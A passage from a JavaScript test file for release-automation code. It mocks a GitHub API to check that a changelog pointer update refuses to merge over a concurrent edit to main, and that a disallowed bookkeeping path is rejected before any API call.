        '  <article id="v4.13.21" class="cf-entry"><header class="cf-entry-head"><span class="cf-version">v4.13.21</span><span class="cf-date">December 22, 2026</span></header><ul class="cf-items"><li><strong>Old.</strong> Details.</li></ul></article>',
        '</Changelog>',
        '',
      ].filter(Boolean).join('\n');
      let mainReads = 0;
      const seenRefs = [];
      let branchPointer = null;
      let branchChangelog = null;
      const raceApi = async (method, route, body) => {
        if (method === 'GET' && route.endsWith('/git/ref/heads/main')) {
          mainReads += 1;
          // Simulate a concurrent site PR merging a changelog edit after branch creation!
          return { object: { sha: mainReads === 1 ? 'main-sha-1' : 'main-sha-2' } };
        }
        const contents = route.match(/\/contents\/([^?]+)\?ref=(.+)$/);
        if (contents && method === 'GET') {
          const file = contents[1];
          const ref = decodeURIComponent(contents[2]);
          seenRefs.push(`${file}@${ref}`);
          if (file === 'published-skill.json') {
            if (ref === 'head-sha' || ref.startsWith('bot/')) return { content: enc(branchPointer ?? pointerJson('4.13.21', 'a'.repeat(64))), sha: 'ptr-branch' };
            return { content: enc(pointerJson('4.13.21', 'a'.repeat(64))), sha: 'ptr-sha' };
          }
          if (file === CHANGELOG_FILE) {
            if (ref === 'main-sha-1') return { content: enc(sampleChangelog()), sha: 'cl-sha-1' };
            if (ref === 'main-sha-2') return { content: enc(sampleChangelog('  <!-- concurrent hotfix note -->')), sha: 'cl-sha-2' };
            if (ref === 'head-sha' || ref.startsWith('bot/')) return { content: enc(branchChangelog ?? sampleChangelog()), sha: 'cl-branch' };
          }
        }
        if (method === 'POST' && route.endsWith('/git/refs')) {
          assert.equal(body.sha, 'main-sha-1', 'branch must be created from the exact pinned main SHA');
          return {};
        }
        if (method === 'PUT' && route.includes(`/contents/${CHANGELOG_FILE}`)) {
          branchChangelog = Buffer.from(body.content, 'base64').toString('utf8');
          return {};
        }
        if (method === 'PUT' && route.includes('/contents/published-skill.json')) {
          branchPointer = Buffer.from(body.content, 'base64').toString('utf8');
          return {};
        }
        if (method === 'GET' && route.includes('/pulls?')) return [];
        if (method === 'POST' && route.endsWith('/pulls')) {
          return {
            number: 11,
            node_id: 'PR_11',
            base: { sha: 'main-sha-1', ref: 'main', repo: { full_name: SITE } },
            head: { sha: 'head-sha', ref: body.head, repo: { full_name: SITE } },
          };
        }
        if (method === 'GET' && route.endsWith('/pulls/11')) {
          return {
            number: 11,
            node_id: 'PR_11',
            base: { sha: 'main-sha-1', ref: 'main', repo: { full_name: SITE } },
            head: { sha: 'head-sha', ref: 'bot/stable-pointer-4.14.0', repo: { full_name: SITE } },
            state: 'open',
            merged: false,
          };
        }
        if (method === 'GET' && route.includes('/compare/')) {
          return { files: [{ filename: 'published-skill.json' }, { filename: CHANGELOG_FILE }] };
        }
        if (method === 'PUT' && route.endsWith('/merge')) throw new Error('must never merge stale changelog over concurrent main edit');
        throw new Error(`unexpected ${method} ${route}`);
      };
      await assert.rejects(
        movePointer(raceApi, {
          channel: 'stable',
          version: '4.14.0',
          sha256: SUM,
          changelog: 'Fresh release lead.\n\n- **Added.** Something new.\n',
          date: 'Dec 26, 2026',
          served: async () => ({ skills: '4.14.0' }),
          changelogServed: async () => true,
          ...quick,
        }),
        (e) => e instanceof NeedsPerson && /does not match expected changelog entry for current main/.test(e.message),
      );
      assert.ok(seenRefs.includes(`${CHANGELOG_FILE}@main-sha-1`), 'initial changelog read must use pinned startMainSha');
      assert.ok(!seenRefs.includes(`${CHANGELOG_FILE}@main`), 'changelog must never be read from moving main ref');
      assert.ok(seenRefs.includes(`${CHANGELOG_FILE}@main-sha-2`), 'must re-check changelog at latest main SHA before merge');
    }

    // Disallowed path fails closed before any API call.
    await assert.rejects(
      bookkeepingToReleaseBranch(api, {
        branch: 'release/skill-4.14.0',
        baseSha: BASE,
        version: '4.14.0',
        manifest: { ...manifest, entries: [{ path: 'crates/cli/src/main.rs', mode: '100644', contentBase64: enc('x') }] },
        generated: ['.claude'],
        ...quick,
      }),
      /disallowed bookkeeping path/,
    );
  });
});
